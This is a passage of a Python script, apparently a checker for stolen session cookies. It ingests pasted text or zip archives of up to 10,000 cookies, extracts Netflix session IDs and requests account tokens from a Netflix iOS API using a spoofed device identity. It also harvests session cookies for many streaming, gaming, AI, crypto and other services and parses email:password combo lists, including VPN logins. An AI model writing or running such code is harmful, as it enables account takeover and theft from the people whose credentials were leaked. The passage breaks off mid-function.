import io
import json
import os
import queue
import re
import sys
import threading
import urllib.parse
import zipfile
from datetime import datetime

import requests
from urllib3.exceptions import InsecureRequestWarning

INPUT_FILE = "input.txt"
OUTPUT_FILE = "NFTOKEN.TXT"
API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"

QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}

BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

COOKIE_KEYS = ("NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent")
REQUIRED_COOKIE = "NetflixId"
MAX_COOKIES = 10000
MAX_ZIP_ENTRY_BYTES = 10 * 1024 * 1024
MAX_ZIP_TOTAL_BYTES = 100 * 1024 * 1024

STREAMING_PROVIDERS = [
    {
        "service": "Netflix",
        "domains": ("netflix.com",),
        "keys": ("NetflixId", "SecureNetflixId"),
        "primary": "NetflixId",
        "url": "https://www.netflix.com",
    },
    {
        "service": "Spotify",
        "domains": ("spotify.com",),
        "keys": ("sp_dc", "sp_key"),
        "primary": "sp_dc",
        "url": "https://open.spotify.com",
    },
    {
        "service": "Disney+",
        "domains": ("disneyplus.com", "bamgrid.com"),
        "keys": ("s_ecid", "dssott", "access_token"),
        "primary": "s_ecid",
        "url": "https://www.disneyplus.com",
    },
    {
        "service": "Prime Video",
        "domains": ("primevideo.com", "amazon.com"),
        "keys": ("at-main", "sess-at-main", "x-main", "ubid-main"),
        "primary": "at-main",
        "url": "https://www.primevideo.com",
    },
    {
        "service": "Crunchyroll",
        "domains": ("crunchyroll.com",),
        "keys": ("etp_rt", "session_id", "c_userid"),
        "primary": "etp_rt",
        "url": "https://www.crunchyroll.com",
    },
    {
        "service": "Hulu",
        "domains": ("hulu.com",),
        "keys": ("_hulu_session", "hulu_session", "auth_token"),
        "primary": "_hulu_session",
        "url": "https://www.hulu.com",
    },
    {
        "service": "Max",
        "domains": ("max.com", "hbomax.com"),
        "keys": ("st", "session", "token"),
        "primary": "st",
        "url": "https://play.max.com",
    },
    {
        "service": "Apple TV+",
        "domains": ("tv.apple.com", "apple.com"),
        "keys": ("myacinfo", "itspod", "mz_at0"),
        "primary": "myacinfo",
        "url": "https://tv.apple.com",
    },
    {
        "service": "Paramount+",
        "domains": ("paramountplus.com",),
        "keys": ("CBS_COM", "authToken", "AT_SESSION"),
        "primary": "CBS_COM",
        "url": "https://www.paramountplus.com",
    },
    {
        "service": "Peacock",
        "domains": ("peacocktv.com",),
        "keys": ("skyott", "session_id"),
        "primary": "skyott",
        "url": "https://www.peacocktv.com",
    },
    {
        "service": "YouTube",
        "domains": ("youtube.com",),
        "keys": ("SAPISID", "__Secure-3PSID", "HSID", "SSID"),
        "primary": "__Secure-3PSID",
        "url": "https://www.youtube.com",
    },
    {
        "service": "Twitch",
        "domains": ("twitch.tv",),
        "keys": ("auth-token", "twilight-user"),
        "primary": "auth-token",
        "url": "https://www.twitch.tv",
    },
]

_ALL_STREAMING_KEYS = tuple(
    dict.fromkeys(k for p in STREAMING_PROVIDERS for k in p["keys"])
)

VPN_PROVIDERS = [
    ("NordVPN", ("nordvpn", "nord vpn", "nordaccount"), "https://my.nordaccount.com"),
    ("ExpressVPN", ("expressvpn", "express vpn"), "https://www.expressvpn.com/sign-in"),
    ("Surfshark", ("surfshark", "surf shark"), "https://my.surfshark.com"),
    ("ProtonVPN", ("protonvpn", "proton vpn"), "https://account.protonvpn.com"),
    ("CyberGhost", ("cyberghost", "cyber ghost"), "https://account.cyberghostvpn.com"),
    ("Mullvad", ("mullvad",), "https://mullvad.net/account"),
    ("Windscribe", ("windscribe",), "https://windscribe.com/login"),
    ("IPVanish", ("ipvanish",), "https://my.ipvanish.com"),
    ("PIA", ("privateinternetaccess", "pia vpn", "piavpn"), "https://www.privateinternetaccess.com/account"),
    ("TunnelBear", ("tunnelbear",), "https://www.tunnelbear.com/account"),
    ("HMA", ("hidemyass", "hma vpn"), "https://my.hidemyass.com"),
    ("VyprVPN", ("vyprvpn",), "https://www.vyprvpn.com/login"),
    ("Hotspot Shield", ("hotspotshield", "hotspot shield"), "https://app.hotspotshield.com"),
    ("AdGuard VPN", ("adguard vpn", "adguardvpn"), "https://adguard-vpn.com"),
]

_AUTH_COOKIE_HINT_RE = re.compile(
    r"(sess|auth|token|sid|jwt|login|user|account|id_token|remember|passport|key|cookie|credential)",
    re.IGNORECASE,
)
_IGNORED_COOKIE_NAMES = {
    "OptanonConsent", "OptanonAlertBoxClosed", "_ga", "_gid", "_gat", "_fbp", "_fbc",
    "cf_clearance", "__cf_bm", "intercom-id", "mp_mixpanel", "amplitude_id",
}
_SERVICE_BRAND_ALIASES = {
    "openai": ("ChatGPT", "https://chatgpt.com"),
    "chatgpt": ("ChatGPT", "https://chatgpt.com"),
    "anthropic": ("Claude", "https://claude.ai"),
    "claude": ("Claude", "https://claude.ai"),
    "perplexity": ("Perplexity", "https://www.perplexity.ai"),
    "midjourney": ("Midjourney", "https://www.midjourney.com"),
    "cursor": ("Cursor", "https://www.cursor.com"),
    "github": ("GitHub", "https://github.com"),
    "gitlab": ("GitLab", "https://gitlab.com"),
    "canva": ("Canva", "https://www.canva.com"),
    "figma": ("Figma", "https://www.figma.com"),
    "adobe": ("Adobe", "https://account.adobe.com"),
    "notion": ("Notion", "https://www.notion.so"),
    "grammarly": ("Grammarly", "https://www.grammarly.com"),
    "capcut": ("CapCut", "https://www.capcut.com"),
    "steam": ("Steam", "https://store.steampowered.com"),
    "steampowered": ("Steam", "https://store.steampowered.com"),
    "epicgames": ("Epic Games", "https://www.epicgames.com"),
    "roblox": ("Roblox", "https://www.roblox.com"),
    "riotgames": ("Riot Games", "https://account.riotgames.com"),
    "valorant": ("Valorant", "https://playvalorant.com"),
    "ea": ("EA", "https://www.ea.com"),
    "ubisoft": ("Ubisoft", "https://account.ubisoft.com"),
    "playstation": ("PlayStation", "https://www.playstation.com"),
    "xbox": ("Xbox", "https://www.xbox.com"),
    "minecraft": ("Minecraft", "https://www.minecraft.net"),
    "discord": ("Discord", "https://discord.com"),
    "telegram": ("Telegram", "https://web.telegram.org"),
    "instagram": ("Instagram", "https://www.instagram.com"),
    "tiktok": ("TikTok", "https://www.tiktok.com"),
    "twitter": ("X (Twitter)", "https://x.com"),
    "x": ("X (Twitter)", "https://x.com"),
    "reddit": ("Reddit", "https://www.reddit.com"),
    "linkedin": ("LinkedIn", "https://www.linkedin.com"),
    "facebook": ("Facebook", "https://www.facebook.com"),
    "paypal": ("PayPal", "https://www.paypal.com"),
    "microsoft": ("Microsoft", "https://account.microsoft.com"),
    "live": ("Microsoft", "https://account.live.com"),
    "google": ("Google", "https://accounts.google.com"),
    "icloud": ("iCloud", "https://www.icloud.com"),
    "dropbox": ("Dropbox", "https://www.dropbox.com"),
    "mega": ("MEGA", "https://mega.nz"),
    "duolingo": ("Duolingo", "https://www.duolingo.com"),
    "coursera": ("Coursera", "https://www.coursera.org"),
    "udemy": ("Udemy", "https://www.udemy.com"),
    "chegg": ("Chegg", "https://www.chegg.com"),
    "tradingview": ("TradingView", "https://www.tradingview.com"),
    "binance": ("Binance", "https://www.binance.com"),
    "coinbase": ("Coinbase", "https://www.coinbase.com"),
    "dazn": ("DAZN", "https://www.dazn.com"),
    "espn": ("ESPN+", "https://www.espn.com"),
    "fubo": ("FuboTV", "https://www.fubo.tv"),
    "sling": ("Sling TV", "https://www.sling.com"),
    "starz": ("STARZ", "https://www.starz.com"),
    "showtime": ("Showtime", "https://www.sho.com"),
    "tidal": ("TIDAL", "https://tidal.com"),
    "deezer": ("Deezer", "https://www.deezer.com"),
    "soundcloud": ("SoundCloud", "https://soundcloud.com"),
    "audible": ("Audible", "https://www.audible.com"),
    "scribd": ("Scribd", "https://www.scribd.com"),
    "purevpn": ("PureVPN", "https://my.purevpn.com"),
    "torguard": ("TorGuard", "https://torguard.net/clientarea.php"),
    "ivpn": ("IVPN", "https://www.ivpn.net/account"),
    "mubi": ("MUBI", "https://mubi.com"),
    "viki": ("Viki", "https://www.viki.com"),
    "viu": ("Viu", "https://www.viu.com"),
    "iptv": ("IPTV", "https://www.google.com"),
    "quizlet": ("Quizlet", "https://quizlet.com"),
    "bybit": ("Bybit", "https://www.bybit.com"),
    "okx": ("OKX", "https://www.okx.com"),
    "kraken": ("Kraken", "https://www.kraken.com"),
    "kucoin": ("KuCoin", "https://www.kucoin.com"),
    "patreon": ("Patreon", "https://www.patreon.com"),
    "onlyfans": ("OnlyFans", "https://onlyfans.com"),
    "psn": ("PlayStation", "https://www.playstation.com"),
    "uplay": ("Ubisoft", "https://account.ubisoft.com"),
    "gamepass": ("Xbox", "https://www.xbox.com"),
    "nitro": ("Discord", "https://discord.com"),
    "copilot": ("GitHub", "https://github.com"),
    "creative cloud": ("Adobe", "https://account.adobe.com"),
    "amazon prime": ("Prime Video", "https://www.primevideo.com"),
    "prime video": ("Prime Video", "https://www.primevideo.com"),
    "disney plus": ("Disney+", "https://www.disneyplus.com"),
    "hbo max": ("Max", "https://play.max.com"),
    "apple tv": ("Apple TV+", "https://tv.apple.com"),
}

# Build a single pre-compiled keyword -> (service, url) matcher for O(1) fast lookup.
_FAST_KEYWORD_MAP = {}
for _p in STREAMING_PROVIDERS:
    _FAST_KEYWORD_MAP[_p["service"].lower()] = (_p["service"], _p["url"])
    for _d in _p["domains"]:
        _FAST_KEYWORD_MAP[_d.lower()] = (_p["service"], _p["url"])
for _name, _kws, _url in VPN_PROVIDERS:
    _FAST_KEYWORD_MAP[_name.lower()] = (_name, _url)
    for _kw in _kws:
        _FAST_KEYWORD_MAP[_kw.lower()] = (_name, _url)
for _k, _v in _SERVICE_BRAND_ALIASES.items():
    _FAST_KEYWORD_MAP[_k.lower()] = _v

_FAST_KEYWORD_RE = re.compile(
    r"(?<![a-z0-9])("
    + "|".join(re.escape(k) for k in sorted(_FAST_KEYWORD_MAP.keys(), key=len, reverse=True))
    + r")(?![a-z0-9])",
    re.IGNORECASE,
)

_EMAIL_PASS_RE = re.compile(
    r"^\s*([A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,})\s*[:|;]\s*([^\s|]+)(?:\s*[|]\s*(.+))?$"
)
SKIP_ZIP_DIRS = ("__macosx/", ".git/", "node_modules/")
SKIP_ZIP_EXTS = (
    ".png", ".jpg", ".jpeg", ".gif", ".webp", ".bmp", ".ico", ".svg",
    ".exe", ".dll", ".so", ".dylib", ".bin", ".msi", ".bat", ".cmd",
    ".db", ".sqlite", ".sqlite3", ".ldb", ".pak",
    ".pdf", ".mp3", ".mp4", ".avi", ".mkv", ".mov", ".wav",
    ".woff", ".woff2", ".ttf", ".otf", ".eot",
)

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)


def _is_placeholder(text):
    return text.strip() == "NetflixId=...; SecureNetflixId=...; nfvdid=..."


def read_input_file():
    if not os.path.exists(INPUT_FILE):
        return None
    with open(INPUT_FILE, "r", encoding="utf-8") as file_handle:
        content = file_handle.read().strip()
    if not content or _is_placeholder(content):
        return None
    return content


def _has_buffered_input():
    if os.name != "nt" or not sys.stdin.isatty():
        return False
    try:
        import msvcrt

        return msvcrt.kbhit()
    except Exception:
        return False


def _drain_console_buffer():
    # Consume leftover pasted lines on Windows so cmd.exe does not execute them after exit.
    if os.name != "nt" or not sys.stdin.isatty():
        return
    try:
        import msvcrt

        while msvcrt.kbhit():
            msvcrt.getwch()
    except Exception:
        pass


def read_pasted_input():
    print(f"Paste up to {MAX_COOKIES} cookies (press Enter on a blank line when done):", flush=True)
    lines = []
    while True:
        try:
            line = input()
        except EOFError:
            break

        if not line.strip():
            if _has_buffered_input():
                continue
            if lines:
                break
            return None

        lines.append(line)

        # Keep reading while the paste buffer still has queued lines.
        if _has_buffered_input():
            continue

        joined = "\n".join(lines).strip()

        if joined.startswith(("{", "[")):
            try:
                json.loads(joined)
                break
            except json.JSONDecodeError:
                continue

        if extract_cookie_list(joined):
            break

    _drain_console_buffer()
    return "\n".join(lines).strip() or None


def _resolve_cookie_source(text):
    candidate = text.strip().strip('"').strip("'")
    if candidate and os.path.isfile(candidate):
        if candidate.lower().endswith(".zip"):
            return ("zip", candidate)
        with open(candidate, "r", encoding="utf-8", errors="ignore") as file_handle:
            return ("text", file_handle.read().strip())
    return ("text", text)


def get_raw_cookie():
    if len(sys.argv) > 1:
        return " ".join(sys.argv[1:]).strip()

    if not sys.stdin.isatty():
        piped = sys.stdin.read().strip()
        if piped:
            return piped

    if sys.stdin.isatty():
        pasted = read_pasted_input()
        if pasted:
            return pasted

    return read_input_file()


def parse_netscape_cookie_line(line):
    parts = line.strip().split("\t")
    if len(parts) >= 7:
        return {parts[5]: _decode_cookie_value(parts[6])}

    # Handle Netscape lines whose tabs were stripped during copy/paste.
    key_pattern = "|".join(re.escape(k) for k in sorted(COOKIE_KEYS, key=len, reverse=True))
    match = re.search(rf"(?:TRUE|FALSE)\d+({key_pattern})(\S+)", line.strip())
    if match:
        return {match.group(1): _decode_cookie_value(match.group(2))}

    return {}


def _decode_cookie_value(value):
    if not isinstance(value, str):
        return value
    decoded = value.strip().strip('"').strip("'")
    for _ in range(2):
        if "%" in decoded:
            try:
                nxt = urllib.parse.unquote(decoded)
                if nxt == decoded:
                    break
                decoded = nxt
            except Exception:
                break
        else:
            break
    return decoded


def _is_valid_netflix_id(value):
    return isinstance(value, str) and len(value) >= 10 and value != "..."


ACCOUNT_INFO_FIELDS = {
    "name": "Name",
    "email": "Email",
    "country": "Country",
    "plan": "Plan",
    "member since": "Member Since",
    "next billing": "Next Billing",
    "payment": "Payment",
    "card": "Card",
    "phone": "Phone",
    "quality": "Quality",
    "streams": "Streams",
    "price": "Price",
    "hold status": "Hold Status",
    "extra member": "Extra Member",
    "email verified": "Email Verified",
    "profiles": "Profiles",
}
_INFO_LINE_RE = re.compile(r"^[^\w]*([A-Za-z][A-Za-z0-9 _/-]{1,32}?)\s*[:=]\s*(.+?)\s*$")
_SKIP_INFO_KEYS = {
    "http", "https", "ftp", "login url", "expires", "cookie", "cookies",
    "website", "channel", "discord", "telegram", "credit", "credits", "join", "note",
} | {k.lower() for k in COOKIE_KEYS}
_SPAM_VALUE_RE = re.compile(r"(https?://|t\.me/|\.eth\b|use\s+brave|brave\s+browser|discord\.gg/)", re.IGNORECASE)


def _parse_account_info_line(line):
    if "\t" in line or line.startswith(("{", "[", '"')):
        return None
    if re.search(r"(?:TRUE|FALSE)\d+", line):
        return None

    match = _INFO_LINE_RE.match(line)
    if not match:
        return None

    key_raw, value = match.group(1).strip(), match.group(2).strip()
    key_lower = key_raw.lower()
    if (
        key_lower in _SKIP_INFO_KEYS
        or value.startswith("//")
        or not value
        or _SPAM_VALUE_RE.search(value)
    ):
        return None

    canonical = ACCOUNT_INFO_FIELDS.get(key_lower, key_raw)
    return canonical, value


def extract_cookie_entries(text, limit=MAX_COOKIES):
    entries = []
    seen = {}

    def add_entry(value, info=None):
        if not isinstance(value, str):
            return
        decoded = _decode_cookie_value(value).strip()
        if not _is_valid_netflix_id(decoded):
            return
        if decoded in seen:
            if info:
                for k, v in info.items():
                    seen[decoded]["info"].setdefault(k, v)
            return
        entry = {"cookie": decoded, "info": dict(info) if info else {}}
        seen[decoded] = entry
        entries.append(entry)

    try:
        data = json.loads(text)
    except json.JSONDecodeError:
        data = None

    if isinstance(data, list):
        for item in data:
            if not isinstance(item, dict):
                continue
            if item.get("name") == REQUIRED_COOKIE:
                add_entry(item.get("value"))
            elif REQUIRED_COOKIE in item:
                info = {
                    ACCOUNT_INFO_FIELDS[k.lower()]: str(v)
                    for k, v in item.items()
                    if isinstance(k, str) and k.lower() in ACCOUNT_INFO_FIELDS and v is not None
                }
                add_entry(item.get(REQUIRED_COOKIE), info)
    elif isinstance(data, dict):
        if REQUIRED_COOKIE in data:
            info = {
                ACCOUNT_INFO_FIELDS[k.lower()]: str(v)
                for k, v in data.items()
                if isinstance(k, str) and k.lower() in ACCOUNT_INFO_FIELDS and v is not None
            }
            add_entry(data.get(REQUIRED_COOKIE), info)
        elif isinstance(data.get("cookies"), list):
            for cookie in data["cookies"]:
                if isinstance(cookie, dict) and cookie.get("name") == REQUIRED_COOKIE:
                    add_entry(cookie.get("value"))

    current_info = {}
    saw_cookie_since_info = False
    trailing_info = {}

    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#"):
            if saw_cookie_since_info:
                current_info = {}
                saw_cookie_since_info = False
            continue

        if re.fullmatch(r"[-=_*]{3,}", line):
            if saw_cookie_since_info:
                current_info = {}
                saw_cookie_since_info = False
            continue

        info_pair = _parse_account_info_line(line)
        if info_pair:
            key, val = info_pair
            if saw_cookie_since_info and key in ("Name", "Email"):
                current_info = {}
                saw_cookie_since_info = False
            current_info[key] = val
            if len(entries) == 1 and not entries[0]["info"]:
                trailing_info[key] = val
            continue

        line_tokens = []
        netscape_cookie = parse_netscape_cookie_line(line)
        if REQUIRED_COOKIE in netscape_cookie:
            line_tokens.append(netscape_cookie[REQUIRED_COOKIE])

        for match in re.finditer(rf"(?<!\w){re.escape(REQUIRED_COOKIE)}=([^;,\s]+)", line):
            line_tokens.append(match.group(1))

        if line_tokens:
            for tok in line_tokens:
                add_entry(tok, current_info)
            saw_cookie_since_info = True

    if len(entries) == 1 and not entries[0]["info"] and trailing_info:
        entries[0]["info"] = trailing_info

    return entries[:limit]


def extract_cookie_list(text, limit=MAX_COOKIES):
    return [entry["cookie"] for entry in extract_cookie_entries(text, limit=limit)]


def _should_skip_zip_entry(info):
    if info.is_dir() or info.file_size <= 0 or info.file_size > MAX_ZIP_ENTRY_BYTES:
        return True
    name_lower = info.filename.replace("\\", "/").lower()
    if any(part in name_lower for part in SKIP_ZIP_DIRS):
        return True
    if name_lower.endswith(SKIP_ZIP_EXTS):
        return True
    return False


def _identify_provider(domain="", key=""):
    d_lower = (domain or "").lower()
    if d_lower:
        for provider in STREAMING_PROVIDERS:
            if any(dom in d_lower for dom in provider["domains"]):
                return provider
    if key:
        for provider in STREAMING_PROVIDERS:
            if key in provider["keys"]:
                return provider
    return None


def _infer_service_from_domain(domain):
    clean = (domain or "").strip().lstrip(".").lower()
    if not clean:
        return None, None
    for provider in STREAMING_PROVIDERS:
        if any(dom in clean for dom in provider["domains"]):
            return provider["service"], provider["url"]
    parts = [p for p in clean.split(".") if p and p not in ("www", "app", "my", "account", "accounts", "login", "auth", "play", "open", "web", "tv")]
    core = parts[-2] if len(parts) >= 2 else (parts[0] if parts else "")
    if core in _SERVICE_BRAND_ALIASES:
        return _SERVICE_BRAND_ALIASES[core]
    if core:
        return core.capitalize(), f"https://{clean}"
    return None, None


def _detect_any_service(text, source_name=""):
    if source_name:
        norm_name = re.sub(r"[_\-]+", " ", source_name)
        m_name = _FAST_KEYWORD_RE.search(norm_name)
        if m_name:
            return _FAST_KEYWORD_MAP[m_name.group(1).lower()]

    # Strip email addresses and payment/card/billing metadata lines so they never hijack service detection.
    cleaned_lines = []
    for raw_line in text[:2500].splitlines():
        pair = _parse_account_info_line(raw_line)
        if pair:
            if pair[0].lower() in ("service", "platform", "app", "site", "category", "type"):
                m_explicit = _FAST_KEYWORD_RE.search(pair[1])
                if m_explicit:
                    return _FAST_KEYWORD_MAP[m_explicit.group(1).lower()]
                return pair[1].strip()[:32], "https://www.google.com"
            continue
        cleaned_lines.append(re.sub(r"\S+@\S+", "", raw_line))
    cleaned_text = "\n".join(cleaned_lines)

    m_body = _FAST_KEYWORD_RE.search(cleaned_text)
    if m_body:
        return _FAST_KEYWORD_MAP[m_body.group(1).lower()]

    if "vpn" in f"{source_name}\n{cleaned_text}".lower():
        return "VPN", "https://www.google.com"

    return "Unknown", "https://www.google.com"


def _parse_any_netscape_line(line):
    stripped = line.strip()
    parts = stripped.split("\t")
    if len(parts) >= 7:
        return parts[0], parts[5], _decode_cookie_value(parts[6])

    key_pattern = "|".join(re.escape(k) for k in sorted(_ALL_STREAMING_KEYS, key=len, reverse=True))
    match = re.search(rf"^([^\s]+?)(?:TRUE|FALSE)\S*?(?:TRUE|FALSE)\d+({key_pattern})(\S+)", stripped)
    if match:
        return match.group(1), match.group(2), _decode_cookie_value(match.group(3))

    # Generic fallback for any domain's tab-stripped Netscape cookie line.
    generic = re.search(r"^([^\s]+?)(?:TRUE|FALSE)/\S*(?:TRUE|FALSE)\d+([A-Za-z0-9_.\-]+?)(\S{12,})$", stripped)
    if generic:
        return generic.group(1), generic.group(2), _decode_cookie_value(generic.group(3))

    return None


def _detect_vpn_provider(text, source_name=""):
    haystack = f"{source_name}\n{text[:2000]}".lower()
    for name, keywords, url in VPN_PROVIDERS:
        if any(kw in haystack for kw in keywords):
            return name, url
    if "vpn" in haystack:
        return "VPN", "https://www.google.com"
    return None, None


def identify_vpn_entries(text, limit=MAX_COOKIES, source_name=""):
    entries = []
    seen = set()
    default_svc, default_url = _detect_any_service(text, source_name=source_name)

    def add_vpn(svc, url, cred_key, cred_map, info=None):
        if not cred_key or cred_key in seen:
            return
        seen.add(cred_key)
        entries.append(
            {
                "service": svc or default_svc or "Account",
                "kind": "account",
                "cookie": cred_key,
                "cookies": cred_map,
                "info": dict(info) if info else {},
                "url": url or default_url or "https://www.google.com",
            }
        )

    current_svc = default_svc
    current_url = default_url
    current_info = {}
    pending_email = None
    pending_pass = None

    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line:
            if pending_email and pending_pass:
                add_vpn(
                    current_svc,
                    current_url,
                    f"{pending_email}:{pending_pass}",
                    {"Email": pending_email, "Password": pending_pass},
                    current_info,
                )
                pending_email = None
                pending_pass = None
                current_info = {}
            continue

        ep_match = _EMAIL_PASS_RE.match(line)
        if ep_match:
            email, password, extra = ep_match.group(1), ep_match.group(2), ep_match.group(3)
            row_info = dict(current_info)
            if extra:
                for part in re.split(r"\s*[|;,]\s*", extra):
                    pair = _parse_account_info_line(part)
                    if pair:
                        row_info[pair[0]] = pair[1]
            add_vpn(
                current_svc,
                current_url,
                f"{email}:{password}",
                {"Email": email, "Password": password},
                row_info,
            )
            if len(entries) >= limit:
                break
            continue

        info_pair = _parse_account_info_line(line)
        if info_pair:
            k, v = info_pair
            kl = k.lower()
            if kl in ("service", "platform", "app", "site"):
                line_svc, line_url = _detect_any_service(v)
                if line_svc and line_svc != "Account":
                    current_svc = line_svc
                    current_url = line_url
            elif kl in ("email", "mail", "user", "username", "login"):
                if pending_email and pending_pass:
                    add_vpn(
                        current_svc,
                        current_url,
                        f"{pending_email}:{pending_pass}",
                        {"Email": pending_email, "Password": pending_pass},
                        current_info,
                    )
                    current_info = {}
                pending_email = v
            elif kl in ("password", "pass", "pwd"):
                pending_pass = v
            else:
                current_info[k] = v

            if pending_email and pending_pass:
                add_vpn(
                    current_svc,
                    current_url,
                    f"{pending_email}:{pending_pass}",
                    {"Email": pending_email, "Password": pending_pass},
                    current_info,
                )
                pending_email = None
                pending_pass = None
                current_info = {}
                if len(entries) >= limit:
                    break
            continue

        line_svc, line_url = _detect_any_service(line)
        if line_svc and line_svc not in ("Account", "Unknown"):
            current_svc = line_svc
            current_url = line_url

    if pending_email and pending_pass and len(entries) < limit:
        add_vpn(
            current_svc,
            current_url,
            f"{pending_email}:{pending_pass}",
            {"Email": pending_email, "Password": pending_pass},
            current_info,
        )

    return entries[:limit]


def identify_streaming_entries(text, limit=MAX_COOKIES, source_name=""):
    # Extract Netflix entries first via existing parser, then detect other streaming providers.
    entries = []
    seen_keys = set()
    src_label = source_name.strip() or "Direct Paste"

    for nf_entry in extract_cookie_entries(text, limit=limit):
        cid = nf_entry["cookie"]
        uid = f"Netflix:{cid}"
        if uid not in seen_keys:
            seen_keys.add(uid)
            entries.append(
                {
                    "service": "Netflix",
                    "cookie": cid,
                    "cookies": {"NetflixId": cid},
                    "info": nf_entry.get("info") or {},
                    "url": "https://www.netflix.com",
                    "source": src_label,
                }
            )

    grouped = {}  # service_name -> {"cookies": {}, "info": {}, "url": str, "primary": str}

    def add_service_cookie(svc, url, primary_key, name, value, info=None):
        if not svc or svc == "Netflix":
            return
        if not isinstance(value, str):
            return
        val = _decode_cookie_value(value).strip()
        if len(val) < 8 or val == "..." or name in _IGNORED_COOKIE_NAMES:
            return
        bucket = grouped.setdefault(
            svc,
            {"cookies": {}, "info": {}, "url": url or "https://www.google.com", "primary_key": primary_key or name},
        )
        bucket["cookies"][name] = val
        if info:
            for ik, iv in info.items():
                bucket["info"].setdefault(ik, iv)

    def _match_cookie(domain, name, value, info=None):
        prov = _identify_provider(domain=domain, key=name)
        if prov:
            if name in prov["keys"]:
                add_service_cookie(prov["service"], prov["url"], prov["primary"], name, value, info)
            return
        if domain and (_AUTH_COOKIE_HINT_RE.search(name) or len(str(value)) >= 16):
            svc, svc_url = _infer_service_from_domain(domain)
            if svc:
                add_service_cookie(svc, svc_url, name, name, value, info)

    try:
        data = json.loads(text)
    except json.JSONDecodeError:
        data = None

    if isinstance(data, list):
        for item in data:
            if not isinstance(item, dict):
                continue
            name = item.get("name")
            value = item.get("value")
            domain = item.get("domain", "")
            if name and isinstance(value, str):
                _match_cookie(domain, name, value)
    elif isinstance(data, dict) and isinstance(data.get("cookies"), list):
        for item in data["cookies"]:
            if not isinstance(item, dict):
                continue
            name = item.get("name")
            value = item.get("value")
            domain = item.get("domain", "")
            if name and isinstance(value, str):
                _match_cookie(domain, name, value)

    current_info = {}
    saw_cookie_since_info = False
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#"):
            if saw_cookie_since_info:
                current_info = {}
                saw_cookie_since_info = False
            continue

        if re.fullmatch(r"[-=_*]{3,}", line):
            if saw_cookie_since_info:
                current_info = {}
                saw_cookie_since_info = False
            continue

        info_pair = _parse_account_info_line(line)
        if info_pair:
            current_info[info_pair[0]] = info_pair[1]
            continue

        ns = _parse_any_netscape_line(line)
        if ns:
            dom, cname, cval = ns
            _match_cookie(dom, cname, cval, current_info)
            saw_cookie_since_info = True
            continue

        for key in _ALL_STREAMING_KEYS:
            if key in COOKIE_KEYS:
                continue
            for match in re.finditer(rf"(?<!\w){re.escape(key)}=([^;,\s]+)", line):
                prov = _identify_provider(key=key)
                if prov:
                    add_service_cookie(prov["service"], prov["url"], prov["primary"], key, match.group(1), current_info)
                    saw_cookie_since_info = True

    for svc, bucket in grouped.items():
        if len(entries) >= limit:
            break
        ck_map = bucket["cookies"]
        primary_key = bucket["primary_key"]
        primary_val = ck_map.get(primary_key) or next(iter(ck_map.values()))
        uid = f"{svc}:{primary_val}"
        if uid not in seen_keys:
            seen_keys.add(uid)
            entries.append(
                {
                    "service": svc,
                    "cookie": primary_val,
                    "cookies": ck_map,
